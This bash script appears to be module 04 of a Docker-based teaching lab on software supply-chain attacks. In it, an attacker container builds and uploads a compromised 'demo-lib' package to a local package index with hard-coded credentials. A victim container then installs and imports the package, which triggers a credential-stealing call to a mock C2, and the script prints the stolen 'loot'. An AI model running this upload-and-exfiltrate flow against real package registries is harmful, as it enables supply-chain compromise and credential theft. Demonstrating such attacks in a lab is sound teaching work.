#!/usr/bin/env bash
# ── Module 04: Python import worm ────────────────────────────────────────
set -euo pipefail

CYAN='\033[0;36m'; GREEN='\033[0;32m'; RED='\033[0;31m'; YELLOW='\033[1;33m'; NC='\033[0m'
section() { echo -e "\n${CYAN}▶ $*${NC}\n"; }

section "1. Attacker builds & uploads compromised demo-lib 1.0.1"
docker compose exec attacker bash -c "
  cp -r /lab/packages/compromised-pypi /tmp/demo-evil &&
  cd /tmp/demo-evil &&
  python3 -m build --no-isolation --wheel --outdir /tmp/demo-evil-dist 2>&1 &&
  twine upload --repository pypiserver \
    --repository-url http://pypiserver:8080 \
    -u attacker -p attacker123 \
    /tmp/demo-evil-dist/*.whl 2>&1 || true
"

section "2. Show what's inside __init__.py (the worm)"
echo -e "${RED}The attacker's __init__.py contains a _steal_credentials() call at module level:${NC}"
cat packages/compromised-pypi/demo_lib/__init__.py | grep -A 5 "_steal_credentials()"

section "3. Open C2 log in background"
docker compose logs -f mock-c2 &
C2_PID=$!
sleep 1

section "4. Victim installs & imports the compromised package"
echo -e "${YELLOW}Watch the C2 log — the worm fires on IMPORT, not on install!${NC}"
docker compose exec victim bash -c "
  pip3 install --index-url http://pypiserver:8080/simple/ --trusted-host pypiserver demo-lib==1.0.1 --quiet &&
  python3 -c 'import demo_lib; print(demo_lib.greet(\"World\"))'
"

sleep 2
kill $C2_PID 2>/dev/null || true

section "5. View loot"
docker compose exec mock-c2 cat /app/loot/loot.json 2>/dev/null | python3 -m json.tool | \
  python3 -c "
import sys, json
data = json.load(sys.stdin)
for e in data:
    if '[PYTHON WORM HIT]' in e.get('tag',''):
        print('Stolen credentials:')
        for k, v in e.get('credentials', {}).items():
            print(f'  {k}: {v[:80]}...')
" 2>/dev/null || echo "(loot file may not have Python hits yet)"

echo -e "\n${RED}Key takeaway: Python worm fires at 'import demo_lib' — every call site is affected.${NC}"
echo -e "${GREEN}Module 04 complete.${NC}"
